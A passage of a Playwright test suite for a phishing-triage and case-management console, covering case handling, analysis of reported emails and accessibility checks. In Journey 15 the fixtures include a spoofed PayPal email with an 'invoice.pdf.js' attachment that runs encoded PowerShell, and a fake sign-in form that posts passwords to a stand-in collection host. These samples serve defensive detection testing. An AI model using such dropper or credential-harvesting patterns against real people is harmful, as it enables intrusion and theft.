    const created = await page.request.post('/api/v1/cases', {
      headers: { 'X-Requested-With': 'NineLives' },
      data: { title, rawInput: 'https://link-test.example/', runCyberbro: false, runPhishingInspection: false }
    });
    const { caseId } = (await created.json()) as { caseId: string };
    const casePath = `/cases/${caseId}`;

    // Signed out, the link shows the gate and nothing about the case, and sign-in returns to the case
    await page.context().clearCookies();
    await page.goto(casePath);
    await expect(page.getByTestId('auth-gate')).toBeVisible();
    await expect(page.getByTestId('case-detail-drawer')).toBeHidden();
    await expect(page.getByTestId('saml-login-btn')).toHaveAttribute('href', `/saml/login?relayState=${encodeURIComponent(casePath)}`);

    await loginViaSamlPost(page, E2E_BASE_URL, { ...analyst, relayState: casePath });
    const drawer = page.getByTestId('case-detail-drawer');
    await expect(drawer).toContainText(title);

    // The address follows the open case, so it can be copied, and "Back" leads to where it was opened
    await page.locator('#caseDrawerCloseBtn').click();
    await expect(drawer).toBeHidden();
    await expect(page).toHaveURL(`${E2E_BASE_URL}/`);
    await openWorkspace(page, 'casesCard');
    await expect(page).toHaveURL(`${E2E_BASE_URL}/#casesCard`);
    await page.getByTestId('cases-body').locator('tr', { hasText: title }).getByTestId('inspect-case-btn').click();
    await expect(page).toHaveURL(`${E2E_BASE_URL}${casePath}`);
    await page.goBack();
    await expect(drawer).toBeHidden();
    await expect(page).toHaveURL(`${E2E_BASE_URL}/#casesCard`);
    await page.goForward();
    await expect(drawer).toContainText(title);
    await page.locator('#caseDrawerCloseBtn').click();
    await openWorkspace(page, 'auditCard');
    await page.goBack();
    await expect(page.locator('#workspaceTitle')).toHaveText('Cases');

    // Somebody can have deleted the case that a link leads to
    await page.goto('/cases/CASE-20260101-00000000');
    await expect(drawer.getByRole('alert')).toHaveText('This case does not exist, or somebody has deleted it.');
    await expect(page.locator('#caseDrawerTitle')).toHaveText('Case not found');
  });

  test('Journey 14 — Analyst Takes, Annotates and Closes a Case, and an Expired Session Is Obvious', async ({ page }) => {
    const analyst = { email: 'case.owner@contoso.com', displayName: 'Case Owner', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST] };
    await loginViaSamlPost(page, E2E_BASE_URL, analyst);
    // The server keeps the earlier cases when Playwright retries a journey.
    const suffix = crypto.randomUUID().slice(0, 8);
    const title = 'Supplier invoice lure ' + suffix;
    const domain = 'supplier-invoice-' + suffix;
    await page.request.post('/api/v1/cases', {
      headers: { 'X-Requested-With': 'NineLives' },
      data: { title, rawInput: `https://${domain}.sbs/pay`, severity: 'High', runCyberbro: false, runPhishingInspection: false }
    });

    // Search covers indicators, including ones pasted defanged
    const row = page.getByTestId('cases-body').locator('tr', { hasText: title });
    await openWorkspace(page, 'casesCard');
    await page.fill('#caseFilter', domain + '[.]sbs');
    await expect(row).toContainText('Unassigned');
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(1);
    await row.getByTestId('inspect-case-btn').click();

    const drawer = page.getByTestId('case-detail-drawer');
    await drawer.getByTestId('case-take-btn').click();
    await expect(row).toContainText('case.owner@contoso.com');
    await expect(row).toContainText('In progress');

    await drawer.getByTestId('drawer-tab-activity').click();
    await drawer.getByTestId('case-note-form').getByLabel('Note').fill('Supplier confirmed it was not them.');
    await drawer.getByTestId('case-note-btn').click();
    await expect(drawer.getByTestId('case-activity')).toContainText('Supplier confirmed it was not them.');

    // Closing needs a classification and an explanation, and looking something up does not lose either
    await drawer.getByTestId('drawer-tab-overview').click();
    await drawer.getByTestId('case-close-btn').click();
    const closeForm = drawer.getByTestId('case-close-form');
    await closeForm.getByTestId('case-close-confirm-btn').click();
    await expect(closeForm).toBeVisible();
    await closeForm.getByLabel('Classification').selectOption('TruePositive');
    await closeForm.getByLabel('What did you find?').fill('Credential phishing, two users reset.');
    // Nothing has answered the checks, so only the analyst knows which link is the bad one
    const bad = closeForm.getByTestId('malicious-choice').getByRole('checkbox', { name: /supplier-invoice/ }).first();
    await expect(bad).not.toBeChecked();
    await bad.check();
    await drawer.getByTestId('drawer-tab-indicators').click();
    await drawer.getByTestId('drawer-tab-overview').click();
    await expect(closeForm.getByLabel('Classification')).toHaveValue('TruePositive');
    await expect(closeForm.getByLabel('What did you find?')).toHaveValue('Credential phishing, two users reset.');
    await expect(bad).toBeChecked();
    await closeForm.getByTestId('case-close-confirm-btn').click();
    await expect(drawer.getByTestId('case-resolution')).toContainText('Credential phishing, two users reset.');
    await expect(drawer.getByTestId('named-indicators')).toHaveText('hxxps://' + domain + '[.]sbs/pay');
    await expect(page.locator('#caseResolutionHeading')).toBeFocused();

    // Closed cases leave the active queue and stay findable
    await expect(row).toHaveCount(0);
    await page.keyboard.press('Escape');
    await page.selectOption('#caseStatusFilter', 'Closed');
    await expect(row).toContainText('Closed');

    // A view with its filters is an address, which survives a reload and can be sent to a colleague
    await expect(page).toHaveURL(/#casesCard\?q=supplier-invoice.*&status=Closed$/);
    await page.reload();
    await expect(page.locator('#caseStatusFilter')).toHaveValue('Closed');
    await expect(row).toContainText('Closed');
    await row.getByTestId('inspect-case-btn').click();
    await drawer.getByTestId('drawer-tab-activity').click();
    await page.reload();
    await expect(drawer.getByTestId('case-activity')).toContainText('Supplier confirmed it was not them.');
    await expect(page.getByTestId('cyberbro-card')).toBeHidden();
    await page.keyboard.press('Escape');
    await openWorkspace(page, 'casesCard');
    await page.selectOption('#caseStatusFilter', 'Closed');

    // A colleague's change made while the case was open is not overwritten
    await row.getByTestId('inspect-case-btn').click();
    await expect(drawer.getByTestId('case-reopen-btn')).toBeVisible();
    const casePath = new URL(page.url()).pathname;
    await page.request.patch(`/api/v1${casePath}`, { headers: { 'X-Requested-With': 'NineLives' }, data: { comment: 'Second look done.' } });
    await drawer.getByTestId('case-reopen-btn').click();
    await expect(page.locator('#toastRegion')).toContainText('changed this case while you had it open');
    await expect(drawer.getByTestId('case-resolution')).toBeVisible();

    // When the session ends, the console says so instead of showing old data, and sign-in returns to the case and draft
    await drawer.getByTestId('drawer-tab-activity').click();
    await expect(drawer.getByTestId('case-activity')).toContainText('Second look done.');
    await drawer.getByTestId('case-note-form').getByLabel('Note').fill('Unsaved thought');
    await page.context().clearCookies();
    await drawer.getByTestId('case-note-btn').click();
    await expect(page.getByTestId('auth-gate')).toContainText('Your unsaved text is kept in this tab');
    await expect(page.getByTestId('soc-workspace')).toBeHidden();
    await expect(page.getByTestId('saml-login-btn')).toHaveAttribute('href', `/saml/login?relayState=${encodeURIComponent(casePath)}`);
    await loginViaSamlPost(page, E2E_BASE_URL, { ...analyst, relayState: casePath });
    await drawer.getByTestId('drawer-tab-activity').click();
    await expect(drawer.getByTestId('case-note-form').getByLabel('Note')).toHaveValue('Unsaved thought');

    // A colleague comes to another conclusion, and whoever had closed the case learns of it
    const other = await page.context().browser()!.newContext({ baseURL: E2E_BASE_URL });
    const theirs = await other.newPage();
    await loginViaSamlPost(theirs, E2E_BASE_URL, { email: 'second.opinion@contoso.com', displayName: 'Second Opinion', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST] });
    const corrected = await theirs.request.patch(`/api/v1${casePath}`, { headers: { 'X-Requested-With': 'NineLives' }, data: { status: 'Closed', classification: 'FalsePositive', comment: 'Known newsletter.' } });
    expect(corrected.ok()).toBe(true);

    // A colleague closes a case while somebody writes a finding for it, and the text is not lost
    const created = await (await page.request.post('/api/v1/cases', { headers: { 'X-Requested-With': 'NineLives' }, data: { title: 'Two at once', rawInput: 'text', runCyberbro: false } })).json();
    await page.goto(`/cases/${created.caseId}`);
    await drawer.getByTestId('case-close-btn').click();
    await closeForm.getByLabel('Classification').selectOption('TruePositive');
    await closeForm.getByLabel('What did you find?').fill('The sender is known from last week.');
    expect((await theirs.request.patch(`/api/v1/cases/${created.caseId}`, { headers: { 'X-Requested-With': 'NineLives' }, data: { status: 'Closed', classification: 'FalsePositive', comment: 'Harmless.' } })).ok()).toBe(true);
    await closeForm.getByTestId('case-close-confirm-btn').click();
    const unsent = drawer.getByTestId('unsent-finding');
    await expect(unsent).toContainText('second.opinion@contoso.com has closed the case while you were writing:');
    await expect(unsent).toContainText('The sender is known from last week.');
    await unsent.getByRole('button', { name: 'Add as Note' }).click();
    await expect(unsent).toHaveCount(0);
    await drawer.getByTestId('drawer-tab-activity').click();
    await expect(drawer.getByTestId('case-activity')).toContainText('The sender is known from last week.');
    await other.close();
    await page.keyboard.press('Escape');
    await openWorkspace(page, 'overviewView');
    await page.click('#refreshAllBtn');
    const change = page.getByTestId('changes-list').locator('li', { hasText: title }).filter({ hasText: 'Closed as false positive' });
    await expect(change).toContainText('second.opinion@contoso.com');
    await expect(page.locator('#navChangesCount')).toBeVisible();
    await change.getByRole('button').click();
    await expect(drawer.getByTestId('case-resolution')).toContainText('Known newsletter.');
    await page.keyboard.press('Escape');
    await expect(change).toHaveCount(0);
    await page.reload();
    await expect(page.getByTestId('attention-list').locator('li').first()).toBeVisible();
    await expect(change).toHaveCount(0);

    // All tabs share one session. A tab that still shows the first name does nothing with the second account.
    await page.goto(`/cases/${created.caseId}`);
    await expect(drawer.getByTestId('case-reopen-btn')).toBeVisible();
    const secondTab = await page.context().newPage();
    await loginViaSamlPost(secondTab, E2E_BASE_URL, { email: 'case.admin@contoso.com', displayName: 'Case Admin', entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN] });
    await drawer.getByTestId('case-reopen-btn').click();
    await expect(page.locator('#toastRegion')).toContainText('This browser is now signed in as case.admin@contoso.com. Nothing was changed.');
    await expect(drawer.getByTestId('case-resolution')).toContainText('Harmless.');
    await expect(page.locator('#authPill')).toContainText('case.admin@contoso.com');
    const afterSwitch = await page.request.get(`/api/v1/cases/${created.caseId}`);
    expect((await afterSwitch.json()).status).toBe('Closed');
    if (process.env.NL_CAPTURE) await page.locator('#toastRegion .toast').filter({ hasText: 'Nothing was changed' }).screenshot({ path: process.env.NL_CAPTURE + '/40-account-change.png' });
  });

  test('Journey 15 — A Reported Phishing Email Becomes a Case With Its Links and Attachments', async ({ page }) => {
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'mail.analyst@contoso.com',
      displayName: 'Mail Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    const base64 = (text: string) => Buffer.from(text).toString('base64');
    const email = [
      'Authentication-Results: spf=fail (sender IP is 203.0.113.9) smtp.mailfrom=paypal.com; dmarc=fail',
      'From: "PayPal Support" <support@paypal.com>',
      'To: mail.analyst@contoso.com',
      'Subject: Your account is limited',
      'Content-Type: multipart/mixed; boundary="b1"',
      '',
      '--b1',
      'Content-Type: text/html',
      'Content-Transfer-Encoding: base64',
      '',
      base64('<a href="https://paypal-login.invalid/verify">https://www.paypal.com/</a>'),
      '--b1',
      'Content-Disposition: attachment; filename="invoice.pdf.js"',
      'Content-Transfer-Encoding: base64',
      '',
      base64("shell.Run('powershell -enc AAAA')"),
      '--b1--'
    ].join('\r\n');

    await openWorkspace(page, 'analystFormsGrid');
    await page.locator('#sampleFile').setInputFiles({ name: 'report.eml', mimeType: 'message/rfc822', buffer: Buffer.from(email) });
    await page.uncheck('#sampleCyberbro');
    await page.click('#analyzeArtifactBtn');
    const card = page.locator('#sampleSummaryCard');
    await expect(card).toContainText('Your account is limited with 1 attachment');
    await expect(card).toContainText('Malicious');
    await expect(card).toContainText("The sender's domain failed authentication");
    await card.getByRole('button', { name: 'Open Case' }).click();

    // The verdict, the reasons and what was left out come first
    const drawer = page.getByTestId('case-detail-drawer');
    await expect(page.getByTestId('case-drawer-verdict')).toContainText('Malicious');
    const reasons = page.getByTestId('verdict-reasons');
    await expect(reasons.locator('li').first()).toContainText('High');
    await expect(reasons).toContainText('www.paypal.com opens paypal-login.invalid');
    await expect(page.getByTestId('verdict-gaps')).toContainText('Threat intelligence was not queried.');
    await expect(page.getByTestId('verdict-gaps')).toContainText('1 link did not answer');

    await drawer.getByTestId('drawer-tab-evidence').click();
    await expect(page.getByTestId('case-drawer-verdict')).toContainText('Malicious');
    await expect(drawer).toContainText('"PayPal Support" <support@paypal.com>');
    await drawer.getByText('Text of the email').click();
    await expect(drawer.locator('.email-text-body')).toHaveText('hxxps://www[.]paypal[.]com/');
    await expect(drawer.getByRole('heading', { name: 'invoice.pdf.js (in report.eml)' })).toBeVisible();
    // A phishing address is never shown in a form that can be opened by accident
    await expect(drawer.getByRole('heading', { name: 'hxxps://paypal-login[.]invalid/verify' })).toBeVisible();
    await expect(drawer).not.toContainText('https://paypal-login.invalid');

    // Not everything that counts is a rule. A page is judged by what its form does, and the analyst has to see that.
    await page.locator('#caseDrawerCloseBtn').click();
    const form = '<!doctype html><title>Sign in</title><form action="https://collect.invalid/p"><input type="password"></form>';
    await page.locator('#sampleFile').setInputFiles({ name: 'invoice.html', mimeType: 'text/html', buffer: Buffer.from(form) });
    await page.click('#analyzeArtifactBtn');
    await expect(card).toContainText('Suspicious');
    await expect(card).toContainText("The page sends what is entered to another site, 'collect.invalid'.");
    await card.getByRole('button', { name: 'Open Case' }).click();
    await expect(reasons.locator('li').first()).toContainText('High');
    await expect(reasons).toContainText("sends what is entered to another site");

    // In a campaign, many people report the same email. Each report is a case, and one finding can be enough for all.
    await page.locator('#caseDrawerCloseBtn').click();
    await page.uncheck('#sampleInspect');
    const report = (name: string, text = '') => [
      `From: ${name} <${name}@contoso.com>`, 'To: reports@contoso.com', 'Subject: 3|a|b', 'Content-Type: multipart/mixed; boundary="r"', '',
      '--r', 'Content-Type: text/plain', '', text, '--r', 'Content-Type: message/rfc822', '',
      'From: hr@garden-club.invalid', `To: ${name}@contoso.com`, 'Subject: Your new plan', 'Content-Type: text/plain', '', `Hello ${name}, see https://garden-club.invalid/plan?for=${name}`, '--r--'
    ].join('\r\n');
    for (const [name, text] of [['ana', ''], ['cy', ''], ['bo', 'I have entered my password!']]) {
      await page.locator('#sampleFile').setInputFiles({ name: 'user-report.eml', mimeType: 'message/rfc822', buffer: Buffer.from(report(name, text)) });
      await page.click('#analyzeArtifactBtn');
      await expect(page.locator('#sampleOutput')).toContainText(`${name}@contoso.com`);
    }
    await openWorkspace(page, 'casesCard');
    const rows = page.locator('#casesBody tr').filter({ hasText: 'Your new plan' });
    // Identical untouched reports (ana + cy) collapse into one campaign row; bo wrote a message and stands out separately.
    await expect(rows).toHaveCount(2);
    const campaignRow = rows.filter({ has: page.getByTestId('campaign-count-badge') });
    await expect(campaignRow).toContainText('2 identical reports');
    await campaignRow.getByTestId('expand-campaign-btn').click();
    await expect(page.locator('#casesBody tr.campaign-members-row li')).toHaveCount(2);
    await campaignRow.getByTestId('expand-campaign-btn').click();
    // Unchecking "Group identical reports" shows all 3 individual rows; re-checking restores the grouped view.
    await page.uncheck('#caseGroupCampaigns');
    await expect(rows).toHaveCount(3);
    await expect(rows.first()).toContainText('3 open reports');
    await page.check('#caseGroupCampaigns');
    await expect(rows).toHaveCount(2);
    // The overview has one row for all who only reported it, and one for whoever wrote something. It shows the first six
    // unassigned cases, so those of the other journeys get an owner.
    const unassigned = await (await page.request.get('/api/v1/cases/queue?status=active&assignedTo=none&limit=200')).json();
    for (const { caseId } of unassigned.cases.filter((c: { title: string }) => !c.title.includes('Your new plan'))) {
      expect((await page.request.patch(`/api/v1/cases/${caseId}`, { headers: { 'X-Requested-With': 'NineLives' }, data: { assignedTo: 'other.shift@contoso.com' } })).ok()).toBe(true);
    }
    await openWorkspace(page, 'overviewView');
    await expect(page.getByTestId('attention-list').locator('li', { hasText: 'Your new plan' })).toHaveCount(2);
    await expect(page.getByTestId('attention-list')).toContainText('“I have entered my password!”');
    await openWorkspace(page, 'casesCard');

    // What somebody writes with a report can be urgent, so it is not hidden in the case
    await expect(rows.filter({ hasText: 'Reported by bo (unverified sender)' })).toContainText('“I have entered my password!”');
    await expect(rows.filter({ hasText: 'Reported by bo (unverified sender)' }).getByTestId('differs-badge')).toContainText('kept separate');
    await page.fill('#caseFilter', 'Ana <');
    await expect(rows).toHaveCount(1);
    await expect(rows).toContainText('Contains ana <ana@contoso[.]com>');
    await page.fill('#caseFilter', '');
    await expect(rows).toHaveCount(2);
    // Handing over the campaign row + standout row with one shared handover note assigns all 3 and keeps the identical pair grouped
    await campaignRow.locator('input[type="checkbox"]').check();
    await expect(page.locator('#selectionCount')).toContainText('2 cases selected');
    await rows.filter({ hasText: 'Reported by bo (unverified sender)' }).locator('input[type="checkbox"]').check();
    await expect(page.locator('#selectionCount')).toContainText('3 cases selected');
    await page.fill('#selectionAssignee', 'mail.analyst@contoso.com');
    await page.fill('#selectionNote', 'Same campaign lure, ready to close');
    await page.click('#assignSelectedBtn');
    await expect(page.locator('.toast').filter({ hasText: '3 cases assigned to mail.analyst@contoso.com with handover note.' })).toBeVisible();
    await expect(rows.filter({ has: page.getByTestId('campaign-count-badge') })).toContainText('Latest note: Same campaign lure, ready to close');
    await openWorkspace(page, 'analystFormsGrid');
    await card.getByRole('button', { name: 'Open Case' }).click();
    await expect(page.getByTestId('reporter-message')).toContainText('I have entered my password!');
    await expect(reasons.locator('dl')).toHaveText('From hr@garden-club.invalid Replies go to The sender Sender checks None recorded Reported by bo <bo@contoso.com> (unverified sender)', { useInnerText: true });
    await drawer.getByTestId('drawer-tab-activity').click();
    await expect(page.getByTestId('case-activity')).toContainText('I have entered my password!');
    await drawer.getByTestId('drawer-tab-overview').click();
    await page.getByTestId('case-close-btn').click();
    await page.getByTestId('same-email').getByLabel('Also close 2 other open reports of this email').check();
    await page.getByTestId('case-close-form').getByLabel('Classification').selectOption('TruePositive');
    await page.getByTestId('case-close-form').getByLabel('What did you find?').fill('Blocked the site and reset the password.');
    await page.getByTestId('case-close-confirm-btn').click();
    await expect(page.locator('.toast').filter({ hasText: '3 cases closed.' })).toBeVisible();
    await expect(rows).toHaveCount(0);

    // Whoever reported it hears what came out, without what the team wrote. The address of an unverified sender is left out.
    const reply = page.getByTestId('reporter-reply');
    await reply.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(reply.getByLabel('Text')).toHaveValue(/Thank you for reporting “Your new plan”\. We have checked it, and it is dangerous\.[^]*The number of your report is CASE-/);
    await expect(reply).toContainText('The sender of the report is unverified, so the address is left out: bo <bo@contoso.com>');
    await reply.getByLabel('Text').fill('Hello Bo,\nthank you & good night');
    await expect(reply.getByRole('link', { name: 'Open in Email App' })).toHaveAttribute('href', 'mailto:?subject=Your%20report%3A%20Your%20new%20plan&body=Hello%20Bo%2C%0D%0Athank%20you%20%26%20good%20night');

    // What somebody has changed is kept until they have copied it
    await page.reload();
    await reply.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(reply.getByLabel('Text')).toHaveValue('Hello Bo,\nthank you & good night');
    // A denied clipboard write must not discard the only edited copy.
    await page.evaluate(() => {
      Object.defineProperty(navigator, 'clipboard', { value: { writeText: async () => { throw new Error('Denied'); } } });
    });
    await reply.getByRole('button', { name: 'Copy Reply' }).click();
    await expect(page.locator('.toast').filter({ hasText: 'Unable to copy reply.' })).toBeVisible();
    await page.reload();
    await reply.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(reply.getByLabel('Text')).toHaveValue('Hello Bo,\nthank you & good night');
    await page.evaluate(() => {
      Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (text: string) => { document.body.dataset.copied = text; } } });
    });
    await reply.getByRole('button', { name: 'Copy Reply' }).click();
    await expect(page.locator('body')).toHaveAttribute('data-copied', 'Hello Bo,\nthank you & good night');
    await expect(page.locator('.toast').filter({ hasText: 'Reply copied to clipboard.' })).toBeVisible();
    await page.reload();
    await reply.getByRole('button', { name: 'Draft Reply' }).click();
    await expect(reply.getByLabel('Text')).toHaveValue(/^Hello,/);
    await reply.getByRole('button', { name: 'Mark as Answered' }).click();
    await expect(reply).toContainText(/Answered by \S+@\S+, \d{4}-/);
    await expect(reply.getByRole('button', { name: 'Draft Reply' })).toBeVisible();
    // Other reporters of the same campaign each have their own reply draft right below
    const campaignReplies = page.getByTestId('campaign-replies');
    await expect(campaignReplies).toContainText('Other reporters of this campaign (2)');
    await campaignReplies.locator('li').first().getByRole('button', { name: 'Draft Reply' }).click();
    await expect(campaignReplies.locator('textarea').first()).toHaveValue(/Thank you for reporting “Your new plan”\. We have checked it, and it is dangerous\./);
    const savingReport = page.waitForEvent('download');
    await page.getByTestId('export-report-without-notes-link').click();
    expect(readFileSync(await (await savingReport).path(), 'utf8')).not.toContain('reset the password');

    // For the monthly report, the lead takes what the queue shows along
    await page.locator('#caseDrawerCloseBtn').click();
    await openWorkspace(page, 'casesCard');
    await page.selectOption('#caseStatusFilter', 'Closed/TruePositive');
    await page.fill('#caseFilter', 'Your new plan');
    await expect(rows).toHaveCount(3);
    const downloading = page.waitForEvent('download');
    await page.getByRole('link', { name: 'Download CSV' }).click();
    const table = readFileSync(await (await downloading).path(), 'utf8').trim().split('\r\n');
    expect(table).toHaveLength(4);
    expect(table[1]).toContain('Reported email: Your new plan');

    // A file that is dropped next to the field is not opened by the browser, but is ready to be checked
    const dropped = await page.evaluateHandle(() => {
      const data = new DataTransfer();
      data.items.add(new File(['<h1>Hello</h1>'], 'hello.html', { type: 'text/html' }));
      return data;
    });
    await page.dispatchEvent('#casesPageInfo', 'dragover', { dataTransfer: dropped });
    await expect(page.locator('#dropHint')).toBeVisible();
    await page.dispatchEvent('#casesPageInfo', 'drop', { dataTransfer: dropped });
    await expect(page.locator('#dropHint')).toBeHidden();
    await expect(page.getByTestId('sample-card')).toBeVisible();
    expect(await page.locator('#sampleFile').evaluate((input: HTMLInputElement) => input.files?.[0]?.name)).toBe('hello.html');
    await page.locator('#sampleFile').setInputFiles([]);

    // Whoever checks the same link later learns at once that somebody has confirmed it
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', 'Link in a text message');
    await page.fill('#rawInput', 'hxxps://garden-club[.]invalid/plan?for=ana');
    await page.reload();
    await expect(page.locator('#rawInput')).toHaveValue('hxxps://garden-club[.]invalid/plan?for=ana');
    await page.uncheck('#runPhishing');
    await page.uncheck('#runCyberbro');
    await page.click('#runTriageBtn');
    await expect(page.locator('#triageSummaryCard').getByTestId('seen-before')).toHaveText('Confirmed as a true positive before: Your new plan');

    // Before they close it, they see how the others were closed, and why
    await page.locator('#triageSummaryCard').getByRole('button', { name: 'Open Case' }).click();
    await page.getByTestId('case-close-btn').click();
    await expect(page.getByTestId('earlier-outcomes')).toContainText('Already closed with the same content: 1 as true positive. 2 true positives had a similar link, or the same sender and subject.');
    await expect(page.getByTestId('earlier-outcomes').locator('li')).toHaveCount(2);
    await page.locator('#caseDrawerCloseBtn').click();
    await openWorkspace(page, 'analystFormsGrid');
    await expect(page.locator('#caseTitle')).toHaveValue('');
    await page.locator('#sampleFile').setInputFiles({ name: 'invoice.html', mimeType: 'text/html', buffer: Buffer.from(form) });
    await page.click('#analyzeArtifactBtn');
    await expect(card.getByTestId('seen-before')).toHaveText('The same file is in another case: Suspicious file: invoice.html');
  });

  test('Journey 16 — Keyboard Navigation, Automated axe Checks and Dark Theme Contrast', async ({ page }, testInfo) => {
    // It checks every workspace twice, and waits for a warning. A busy machine needs more than a minute for that.
    test.slow();
    await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'keyboard.analyst@contoso.com',
      displayName: 'Keyboard Analyst',
      entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    const audit = async (view: string) => {
      await page.evaluate(readFileSync(require.resolve('axe-core/axe.min.js'), 'utf8'));
      const problems = await page.evaluate(async () => {
        const { axe } = window as unknown as { axe: { run(options: object): Promise<{ violations: { id: string; nodes: { target: string[] }[] }[] }> } };
        const result = await axe.run({ runOnly: ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa', 'best-practice'] });
        return result.violations.map((v) => `${v.id}: ${v.nodes.map((n) => n.target.join(' ')).join(', ')}`);
      });
      expect(problems, `accessibility problems in ${view}`).toEqual([]);

      // The same with the dark colours. Only the contrast is different.
      const faint = await page.evaluate(async () => {
        const { axe } = window as unknown as { axe: { run(options: object): Promise<{ violations: { nodes: { target: string[]; failureSummary?: string }[] }[] }> } };
        // Until the fade of the colours has ended, however long that takes on a busy machine
        const settled = async () => {
          await new Promise((resolve) => { requestAnimationFrame(() => requestAnimationFrame(resolve)); });
          const fades = Promise.allSettled(document.getAnimations().map((animation) => animation.finished));
          await Promise.race([fades, new Promise((resolve) => { setTimeout(resolve, 5_000); })]);
        };
        document.documentElement.dataset.theme = 'dark';
        await settled();
        const result = await axe.run({ runOnly: { type: 'rule', values: ['color-contrast'] } });
        document.documentElement.dataset.theme = 'light';
        await settled();
        return result.violations.flatMap((v) => v.nodes.map((n) => `${n.target.join(' ')}: ${n.failureSummary?.match(/contrast of [\d.]+[^)]*\)/)?.[0] ?? ''}`));
      });
      expect(faint, `too little contrast in the dark in ${view}`).toEqual([]);
    };
    const suffix = testInfo.retry ? ` ${testInfo.retry}` : '';
    const title = `Case for the keyboard${suffix}`;
    await audit('the overview');
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', title);
    await page.fill('#rawInput', 'Beacon to 198.51.100.44');
    await page.uncheck('#runPhishing');
    await page.uncheck('#runCyberbro');
    await page.click('#caseForm button[type="submit"]');
    await expect(page.locator('#triageSummaryCard')).toContainText('Case CASE-');
    for (const workspace of ['analystFormsGrid', 'cyberbroCard', 'chambersCard', 'reportsCard', 'auditCard', 'rbacCard', 'systemCard', 'casesCard'] as const) {
      await openWorkspace(page, workspace);
      await audit(workspace);
    }
    const inspect = page.getByTestId('cases-body').locator('tr', { hasText: title }).getByTestId('inspect-case-btn');
    await expect(inspect).toBeVisible();

    // Several people report the same email, so the title alone does not tell the cases apart
    await expect(inspect).toHaveAccessibleDescription(/^CASE-\S+ Entered by hand/);
    await expect(page.getByRole('rowheader', { name: title })).toBeVisible();

    // A filter says what it has found, also when that is nothing or as much as before
    const announcer = page.locator('#announcer');
    await page.fill('#caseFilter', 'no such case at all');
    await expect(announcer).toHaveText('No cases match these filters.');
    await page.fill('#caseFilter', title);
    await expect(page.locator('#casesPageInfo')).toContainText('Showing 1 of 1 case');
    await page.fill('#caseFilter', title.toLowerCase());
    await expect(announcer).toContainText('Showing 1 of 1 case');
    await page.fill('#caseFilter', '');
    await expect(inspect).toBeVisible();

    // A jump to another workspace says where it has led
    for (const [word, name] of [['system', 'System'], ['cases', 'Cases']]) {
      await page.keyboard.press('ControlOrMeta+k');
      await page.keyboard.type(word);
      await page.keyboard.press('Enter');
      await expect(page.locator('#workspaceTitle')).toHaveText(name);
      await expect(page.locator('#workspaceTitle')).toBeFocused();
    }

    // The keyboard moves into the open case, stays there, and returns to the same case afterwards
    const drawer = page.getByTestId('case-detail-drawer');
    const focusIsInDrawer = () => page.evaluate(() => document.getElementById('caseDetailDrawer')!.contains(document.activeElement));
    await inspect.focus();
    await page.keyboard.press('Enter');
    await expect(drawer).toBeFocused();
    for (let i = 0; i < 40; i++) {
      await page.keyboard.press('Tab');
      expect(await focusIsInDrawer() || (await page.evaluate(() => document.activeElement === document.body)), 'focus left the open case').toBe(true);
    }
    for (const tab of ['overview', 'activity', 'indicators', 'evidence', 'response', 'raw']) {
      await drawer.getByTestId(`drawer-tab-${tab}`).click();
      await audit(`the ${tab} tab of a case`);
    }

    // The contrast themes of Windows replace all colours, so what only a colour said has to be said by one of theirs
    await page.emulateMedia({ forcedColors: 'active' });
    if (await page.evaluate(() => matchMedia('(forced-colors: active)').matches)) {
      const style = (selector: string, property: string) =>
        page.locator(selector).first().evaluate((element, name) => getComputedStyle(element).getPropertyValue(name), property);
      const system = (color: string) => page.evaluate((name) => {
        const probe = document.body.appendChild(document.createElement('i'));
        probe.style.color = name;
        const value = getComputedStyle(probe).color;
        probe.remove();
        return value;
      }, color);
      const [highlight, onHighlight, text] = [await system('Highlight'), await system('HighlightText'), await system('CanvasText')];
      expect(new Set([highlight, onHighlight]).size).toBe(2);
      await expect.poll(() => style('.drawer-tab.is-active', 'background-color')).toBe(highlight);
      await expect.poll(() => style('.rail-link.is-active', 'background-color')).toBe(highlight);
      // The chart is in another workspace, and a browser need not look at what nobody sees
      const keyColor = (className: string) => page.evaluate((name) => {
        const key = document.body.appendChild(Object.assign(document.createElement('span'), { className: name }));
        const value = getComputedStyle(key).backgroundColor;
        key.remove();
        return value;
      }, className);
      expect(await keyColor('chart-key is-threat')).toBe(text);
      expect(await keyColor('chart-key')).not.toBe(text);

      await drawer.getByTestId('drawer-tab-raw').focus();
      await page.keyboard.press('ArrowLeft');
      await expect.poll(() => style('.drawer-tab.is-active', 'outline-color')).toBe(onHighlight);
      await expect.poll(() => style('.drawer-tab.is-active', 'outline-style')).toBe('solid');

      // Only what has the focus has a frame around it
      const framed = () => page.evaluate(() => [...document.querySelectorAll('.btn, input, select, textarea')]
        .filter((element) => element !== document.activeElement && element.checkVisibility() && getComputedStyle(element).outlineStyle !== 'none').length);
      expect(await framed()).toBe(0);
    }
    await page.emulateMedia({ forcedColors: 'none' });

    // At 400 % zoom, a laptop has 256 px of height. The header of the case makes room, and its tabs stay.
    await page.setViewportSize({ width: 320, height: 256 });
    await drawer.getByTestId('drawer-tab-overview').click();
    await drawer.evaluate((element) => { element.scrollTop = element.scrollHeight; });
    const tabs = (await drawer.getByTestId('drawer-tab-overview').boundingBox())!;
    expect(tabs.y).toBeGreaterThanOrEqual(0);
    expect(tabs.y + tabs.height).toBeLessThan(64);

    // Going back with the keyboard, nothing that has the focus is behind the tabs
    const top = () => page.evaluate(() => {
      const bar = document.querySelector('.drawer-tabs')!.getBoundingClientRect().bottom;
      const element = document.activeElement!;
      return element.closest('.drawer-body') ? element.getBoundingClientRect().top - bar : 0;
    });
    await drawer.locator('.drawer-body').locator('button, input, select, textarea, a').last().focus();
    for (let step = 0; step < 12; step++) {
